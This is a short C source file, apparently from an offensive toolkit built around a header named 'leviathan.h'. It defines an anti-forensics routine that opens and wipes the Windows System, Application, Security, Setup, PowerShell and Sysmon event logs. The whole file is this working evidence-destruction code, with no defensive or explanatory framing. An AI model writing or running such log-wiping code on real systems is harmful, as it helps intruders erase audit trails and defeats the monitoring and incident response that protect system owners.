#include "../include/leviathan.h"
void af_clean_events(void){const char*L[]={"System","Application","Security","Setup","Windows PowerShell","Microsoft-Windows-Sysmon/Operational",NULL};for(int i=0;L[i];i++){HANDLE h=OpenEventLogA(NULL,L[i]);if(h){ClearEventLogA(h,NULL);CloseEventLog(h);}}}
